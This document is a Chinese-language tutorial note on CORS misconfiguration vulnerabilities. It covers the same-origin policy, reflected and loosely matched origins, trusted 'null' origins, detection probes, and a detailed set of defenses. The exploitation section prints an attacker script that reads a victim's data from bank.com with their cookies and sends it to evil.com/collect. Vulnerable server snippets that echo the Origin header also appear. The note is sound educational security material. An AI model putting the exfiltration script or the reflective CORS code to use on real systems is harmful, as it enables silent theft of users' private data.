---
title: 什么是 CORS 漏洞
published: 2026-12-25T12:00:00+08:00
description: 什么是 CORS 漏洞
tags:
  - 笔记
category: 笔记（网安）
draft: false
pinned: false
lang: zh-CN
author: Ynm
comment: true
---

先说结论：**CORS 本身不是漏洞，它是浏览器的一项安全机制。所谓"CORS 漏洞"，指的是服务端的 CORS 配置写错了，导致本不该被跨域读取的数据，被任意网站读走了。**

和前面聊的 XXE、报错注入一样，本质都是**功能被滥用**，而不是协议有 bug。


## 一、前置知识：同源策略（SOP）

浏览器的铁律：**一个源的 JS，不能读取另一个源的响应内容。**

"同源"要求三要素完全一致：

```text wrap
https://shop.example.com:443/page
└─┬─┘   └──────┬──────┘└┬┘
 协议        主机        端口
```

|对比|是否同源|
|---|---|
|`http://a.com` vs `https://a.com`|❌ 协议不同|
|`https://a.com` vs `https://www.a.com`|❌ 主机不同|
|`https://a.com` vs `https://a.com:8443`|❌ 端口不同|
|`https://a.com/x` vs `https://a.com/y`|✅ 路径不影响|

**关键点**：同源策略**只限制"读取"**，不限制"发送"。跨域的 POST 请求照样能发出去，只是攻击者的 JS 读不到响应。这一点决定了 CSRF 和 CORS 的区别（后面会讲）。



## 二、CORS 是什么：官方的"跨域通行证"

CORS 的全称是 Cross-Origin Resource Sharing，中文叫**跨域资源共享**。

现实业务必须跨域（前后端分离、CDN、微服务），于是有了 CORS 机制：**服务端通过响应头，明确告诉浏览器"我允许某某源来读我"。**

### 两类请求

**简单请求**（GET/POST/HEAD + 简单头部），浏览器直接发，服务端在响应里带上：

```text wrap
Access-Control-Allow-Origin: https://app.example.com
```

浏览器看到这个头，且值匹配当前页面源，才把响应交给 JS。

**预检请求**（PUT/DELETE、自定义头、`Content-Type: application/json` 等），浏览器先发一个 `OPTIONS` 探路：

```text wrap
OPTIONS /api/user/info HTTP/1.1
Origin: https://app.example.com
Access-Control-Request-Method: PUT
Access-Control-Request-Headers: authorization
```

服务端同意后才发真实请求：

```text wrap
Access-Control-Allow-Origin: https://app.example.com
Access-Control-Allow-Methods: GET, POST, PUT
Access-Control-Allow-Headers: authorization, content-type
Access-Control-Allow-Credentials: true
Access-Control-Max-Age: 86400
```

### 核心响应头一览

|响应头|作用|危险配置|
|---|---|---|
|`Access-Control-Allow-Origin`|允许哪个源读|`*` 或**动态反射任意 Origin**​|
|`Access-Control-Allow-Credentials`|是否允许携带 Cookie|`true` + 宽松 Origin = 灾难|
|`Access-Control-Allow-Methods`|允许的方法|无脑全开|
|`Access-Control-Allow-Headers`|允许的自定义头|无脑全开|
|`Access-Control-Expose-Headers`|允许 JS 读哪些响应头|—|


## 三、四种典型的错误配置

### 1. 反射任意 Origin（最经典、最致命）

开发者图省事，把请求里的 `Origin` 原样回写：

```text wrap
String origin = request.getHeader("Origin");
response.setHeader("Access-Control-Allow-Origin", origin);   // 💀
response.setHeader("Access-Control-Allow-Credentials", "true");
```

于是攻击者在自己网站 `https://evil.com` 里发请求，服务端回：

```text wrap
Access-Control-Allow-Origin: https://evil.com
Access-Control-Allow-Credentials: true
```

浏览器认为"服务端确实允许 evil.com 读"，**连同用户的 Cookie 一起把响应交给了攻击者**。

**危害等级**：等同于账户接管。攻击者能读到受害者在目标站的私信、订单、手机号、CSRF Token……

### 2. 通配符 `*` 配 `Credentials: true`

```text wrap
Access-Control-Allow-Origin: *
Access-Control-Allow-Credentials: true
```

**浏览器会直接拒绝**——规范明确规定这两者不能共存。所以这种写法本身不构成漏洞，但反映出开发者的认知混乱，往往还伴随其他问题。

⚠️ 但注意：**`*` 单独使用（不带 Credentials）仍然有风险**。如果接口靠 IP 白名单、内网可达性做鉴权，或者返回的是无需 Cookie 的敏感数据（如公开但未索引的用户资料），`*` 会让任意网站都能读。

### 3. 前缀/后缀/子串匹配不严谨

```text wrap
if (origin.startsWith("https://example.com")) {
    response.setHeader("Access-Control-Allow-Origin", origin);
}
```

绕过方式：

|攻击者注册的域名|是否能过|
|---|---|
|`https://example.com.evil.com`|✅ 前缀匹配命中|
|`https://evilexample.com`|✅ 若用 `contains`|
|`https://example.com.cn`|✅ 若只比域名主体|

还有更隐蔽的：`https://example.com` 后面加 ``\` 或`` @`，利用某些解析器差异。

### 4. `null` 源被信任

```text wrap
if ("null".equals(origin)) { allow(); }
```

`Origin: null` 可以从这些场景产生：

- `sandbox` 属性的 iframe
- `data:` URL 页面
- 本地 `file://` 打开的 HTML
- 跨域重定向后的某些情况

攻击者只要做一个 `<iframe sandbox="allow-scripts" srcdoc="...">`，里面的脚本 Origin 就是 `null`，直接绕过。


## 四、完整利用链（以反射 Origin 为例）

**目标**：`https://bank.com/api/me` 返回用户信息，需要 Cookie 鉴权。

**服务端错误配置**：

```text wrap
response.setHeader("Access-Control-Allow-Origin", request.getHeader("Origin"));
response.setHeader("Access-Control-Allow-Credentials", "true");
```

**攻击者页面**​ `https://evil.com/x.html`：

```text wrap
<script>
fetch('https://bank.com/api/me', {
    credentials: 'include'          // 关键：带上受害者的 Cookie
})
.then(r => r.text())
.then(data => {
    // data 里就是受害者的姓名、余额、手机号
    fetch('https://evil.com/collect?d=' + encodeURIComponent(data));
});
</script>
```

**受害者只需要做一件事**：在已登录 bank.com 的状态下，访问了 evil.com。整个过程**没有任何弹窗、没有异常现象**，数据静默外泄。

> 这就是 CORS 漏洞比 CSRF 更危险的地方：**CSRF 只能"让服务器做事"，CORS 漏洞能"把数据读回来"**。


## 五、CORS 漏洞 vs CSRF：别再混淆

|维度|CORS 配置错误|CSRF|
|---|---|---|
|利用点|服务端响应头写错|服务端不校验请求来源|
|攻击者能得到什么|**能读到响应数据**​|只能让请求被执行，读不到结果|
|是否需要 Cookie|需要（配合 `credentials: include`）|需要|
|典型危害|**数据窃取、账户接管**​|改密码、转账、发帖|
|防御|严格白名单 + 精确匹配|CSRF Token / SameSite Cookie|

**一句话区分**：CSRF 是"替你操作"，CORS 漏洞是"偷看你的数据"。


## 六、怎么发现

### 手工测试三步法

**第 1 步**：正常请求，看响应头

```text wrap
curl -i https://target.com/api/user -H "Origin: https://evil.com"
```

观察返回：

- `Access-Control-Allow-Origin: https://evil.com` → **反射，高危**
- `Access-Control-Allow-Origin: *` → 看是否带敏感数据
- `Access-Control-Allow-Credentials: true` → 结合上面判断

**第 2 步**：测各种畸形 Origin

```text wrap
Origin: https://target.com.evil.com
Origin: https://evil-target.com
Origin: null
Origin: https://target.com:evil.com
```

**第 3 步**：确认是否真的能读到数据

在浏览器 console 里（先登录目标站，再打开任意页面）：

```text wrap
fetch('https://target.com/api/user', {credentials:'include'})
  .then(r=>r.json()).then(console.log)
```

能打印出数据 = 确认可利用。

### 工具

- **Burp 插件**：`CORS Misconfiguration Scanner`、`Autorize`
- **curl / httpx**：批量扫响应头
- **浏览器 DevTools**：Network 面板看 `Access-Control-*` 头


## 七、防御：正确姿势

### 1. 严格白名单，精确全等匹配

```text wrap
private static final Set<String> ALLOWED = Set.of(
    "https://app.example.com",
    "https://admin.example.com"
);

String origin = request.getHeader("Origin");
if (origin != null && ALLOWED.contains(origin)) {   // 全等，不用 startsWith
    response.setHeader("Access-Control-Allow-Origin", origin);
    response.setHeader("Access-Control-Allow-Credentials", "true");
    response.setHeader("Vary", "Origin");            // 重要！见下
}
```

**千万别用**​ `startsWith` / `endsWith` / `contains` / 正则模糊匹配。

### 2. 必须加 `Vary: Origin`

否则 CDN / 反向代理 / 浏览器缓存可能把"A 源的响应"复用给"B 源"，造成**缓存投毒式的跨域泄露**。这是很多人漏掉的一环。

### 3. 不需要跨域就别开 CORS

同源部署（前端静态资源和 API 同一个域名）是最安全的架构。CORS 只在真正必要时开，且**只对必要的接口开**。

### 4. 敏感接口额外加固

- 转账、改密、查余额这类接口，除了 CORS 白名单，再加 **CSRF Token**​ 或 **自定义请求头校验**（如要求 `X-Requested-With`，因为跨域带自定义头会触发预检，预检能被服务端拒绝）
- 用 **SameSite=Lax/Strict**​ 的 Cookie，从源头降低跨站请求带凭证的可能

### 5. 拒绝 `null` 源

```text wrap
if (origin == null || "null".equals(origin)) return;   // 直接不放行
```

### 6. 网关层统一治理

在 Nginx / API Gateway 层集中配置 CORS，避免每个微服务各写一套、水平参差。

```text wrap
map $http_origin $cors_ok {
    default                       "";
    "https://app.example.com"     $http_origin;
    "https://admin.example.com"   $http_origin;
}

add_header Access-Control-Allow-Origin $cors_ok always;
add_header Access-Control-Allow-Credentials "true" always;
add_header Vary Origin always;
```


## 八、一句话记忆

> **CORS 漏洞 = 服务端把"通行证"发给了所有人。**
> 
> 判断口诀：**看 `Allow-Origin` 是不是跟着 `Origin` 变、看 `Credentials` 是不是 `true`、看匹配是不是模糊的。**​ 三者凑齐，基本就是账户接管级别。